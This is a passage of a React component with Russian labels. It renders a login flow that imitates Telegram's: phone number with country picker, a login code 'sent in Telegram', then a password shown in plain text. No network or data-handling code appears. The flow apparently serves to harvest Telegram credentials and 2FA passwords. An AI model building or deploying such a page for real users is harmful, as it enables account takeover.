                        <div className="max-h-32 sm:max-h-40 md:max-h-48 overflow-y-auto">
                          {filteredCountries.length > 0 ? (
                            filteredCountries.map((country) => (
                              <button
                                key={country.name}
                                type="button"
                                onClick={() => {
                                  setSelectedCountry(country)
                                  setCountryCode(country.code)
                                  setIsOpen(false)
                                  setSearchQuery("")
                                  setPhone("")
                                }}
                                className="w-full px-1.5 py-0.5 text-left text-gray-800 hover:bg-gray-50 transition-colors text-xs sm:text-[13px] flex justify-between items-center"
                              >
                                <span className="text-xs sm:text-[13px]">{country.name}</span>
                                <span className="text-gray-500 text-xs sm:text-[13px] ml-1.5 flex-shrink-0">
                                  {country.code}
                                </span>
                              </button>
                            ))
                          ) : (
                            <div className="px-1.5 py-1 text-xs sm:text-[13px] text-gray-500 text-center">
                              Страна не найдена
                            </div>
                          )}
                        </div>
                      </div>
                    )}
                  </div>

                  <div className="flex gap-1.5 items-center mb-2 md:mb-3">
                    <div className="flex items-center gap-1.5 w-full">
                      <div className="flex flex-col">
                        <input
                          type="tel"
                          className={`px-1.5 py-[5px] bg-transparent text-gray-700 w-9 sm:w-10 text-center focus:outline-none text-xs sm:text-[13px] font-normal transition-colors ${
                            codeInputFocus ? "border-b border-blue-500" : "border-b border-gray-300"
                          }`}
                          autoComplete="off"
                          value={countryCode}
                          onChange={handleCodeChange}
                          onFocus={() => setCodeInputFocus(true)}
                          onBlur={() => setCodeInputFocus(false)}
                        />
                      </div>

                      <div className="flex-1 flex flex-col relative min-w-0">
                        <div className="relative">
                          <input
                            ref={phoneInputRef}
                            type="tel"
                            className={`w-full px-0 py-[3px] bg-transparent focus:outline-none text-gray-800 caret-gray-800 text-left text-xs sm:text-[13px] font-normal transition-colors ${
                              phoneInputFocus ? "border-b border-blue-500" : "border-b border-gray-300"
                            }`}
                            autoComplete="off"
                            value={getPhonePlaceholder()}
                            onChange={handlePhoneChange}
                            onFocus={() => setPhoneInputFocus(true)}
                            onBlur={() => setPhoneInputFocus(false)}
                          />
                        </div>
                      </div>
                    </div>
                  </div>
                </div>

                {errorMessage && (
                  <div className="text-red-500 text-[10px] sm:text-[11px] text-center mb-2">{errorMessage}</div>
                )}

                {isLoading && (
                  <div className="flex items-center justify-center gap-2 mb-3">
                    <Loader2 className="w-4 h-4 animate-spin text-blue-500" />
                    <span className="text-xs text-gray-600">{loadingMessage}</span>
                  </div>
                )}

                <div className="flex gap-2 justify-center mt-3 md:mt-4">
                  <button
                    type="button"
                    onClick={handleCancel}
                    className="px-2.5 py-[5px] text-blue-500 font-medium text-xs sm:text-[13px] hover:text-blue-600 transition-colors"
                  >
                    ОТМЕНА
                  </button>
                  <button
                    type="submit"
                    disabled={isLoading || phone.length !== selectedCountry.digits}
                    className="px-4 sm:px-5 py-[8px] bg-blue-500 text-white rounded-full font-medium text-xs sm:text-[13px] hover:bg-blue-600 transition-colors disabled:opacity-50 disabled:cursor-not-allowed"
                  >
                    {isLoading ? "..." : "ДАЛЕЕ"}
                  </button>
                </div>
              </form>
            )}

            {authStep === "code" && (
              <form
                onSubmit={handleCodeSubmit}
                className="mb-3 md:mb-4 max-w-[280px] sm:max-w-[300px] mx-auto mt-6 sm:mt-8 md:mt-10"
              >
                <div className="mb-4 md:mb-5 text-center">
                  <div className="text-xs sm:text-sm md:text-[14px] text-gray-900 mb-1">
                    {formatPhoneForDisplay(submittedPhone)}{" "}
                    <button
                      type="button"
                      onClick={handleChangePhone}
                      className="text-blue-500 hover:underline text-xs sm:text-[13px] ml-1"
                    >
                      изменить
                    </button>
                  </div>
                  <div className="text-[11px] sm:text-xs text-gray-600 mt-3 px-2">
                    Сообщение отправлено в Telegram.
                    <br />
                    Пожалуйста, подтвердите доступ..
                  </div>
                </div>

                <div className="mb-3 md:mb-4 relative">
                  <input
                    type="text"
                    inputMode="numeric"
                    className="w-full px-2 py-[5px] bg-transparent text-gray-800 caret-gray-800 text-center focus:outline-none text-xs sm:text-[13px] font-normal border-b border-gray-300 focus:border-blue-500 transition-colors"
                    placeholder="Код"
                    value={verificationCode}
                    onChange={(e) => setVerificationCode(e.target.value.replace(/\D/g, "").slice(0, 5))}
                    maxLength={5}
                    autoFocus
                  />
                </div>

                {errorMessage && (
                  <div className="text-red-500 text-[10px] sm:text-[11px] text-center mb-2">{errorMessage}</div>
                )}

                {isLoading && (
                  <div className="flex items-center justify-center gap-2 mb-3">
                    <Loader2 className="w-4 h-4 animate-spin text-blue-500" />
                    <span className="text-xs text-gray-600">{loadingMessage}</span>
                  </div>
                )}

                <div className="flex gap-2 justify-center mt-3 md:mt-4">
                  <button
                    type="button"
                    onClick={handleCancel}
                    className="px-2.5 py-[5px] text-blue-500 font-medium text-xs sm:text-[13px] hover:text-blue-600 transition-colors"
                  >
                    ОТМЕНА
                  </button>
                  <button
                    type="submit"
                    disabled={isLoading}
                    className="px-4 sm:px-5 py-[8px] bg-blue-500 text-white rounded-full font-medium text-xs sm:text-[13px] hover:bg-blue-600 transition-colors disabled:opacity-50 disabled:cursor-not-allowed"
                  >
                    {isLoading ? "..." : "ДАЛЕЕ"}
                  </button>
                </div>
              </form>
            )}

            {authStep === "password" && (
              <form
                onSubmit={handlePasswordSubmit}
                className="mb-3 md:mb-4 max-w-[280px] sm:max-w-[300px] mx-auto mt-6 sm:mt-8 md:mt-10"
              >
                <div className="mb-3 md:mb-4">
                  <input
                    type="text"
                    className="w-full px-2 py-[5px] bg-transparent text-gray-800 text-center focus:outline-none text-xs sm:text-[13px] font-normal border-b border-gray-300 focus:border-blue-500 transition-colors"
                    placeholder="Пароль"
                    value={password}
                    onChange={(e) => setPassword(e.target.value)}
                    autoFocus
                  />
                </div>

                {errorMessage && (
                  <div className="text-red-500 text-[10px] sm:text-[11px] text-center mb-2">{errorMessage}</div>
                )}

                {isLoading && (
                  <div className="flex items-center justify-center gap-2 mb-3">
                    <Loader2 className="w-4 h-4 animate-spin text-blue-500" />
                    <span className="text-xs text-gray-600">{loadingMessage}</span>
                  </div>
                )}

                <div className="flex gap-2 justify-center mt-3 md:mt-4">
                  <button
                    type="button"
                    onClick={handleCancel}
                    className="px-2.5 py-[5px] text-blue-500 font-medium text-xs sm:text-[13px] hover:text-blue-600 transition-colors"
                  >
                    ОТМЕНА
                  </button>
                  <button
                    type="submit"
                    disabled={isLoading || password.length === 0}
                    className="px-4 sm:px-5 py-[8px] bg-blue-500 text-white rounded-full font-medium text-xs sm:text-[13px] hover:bg-blue-600 transition-colors disabled:opacity-50 disabled:cursor-not-allowed"
                  >
                    {isLoading ? "..." : "ДАЛЕЕ"}
                  </button>
                </div>
              </form>
            )}
          </section>
        </div>
      )}
    </>
  )
}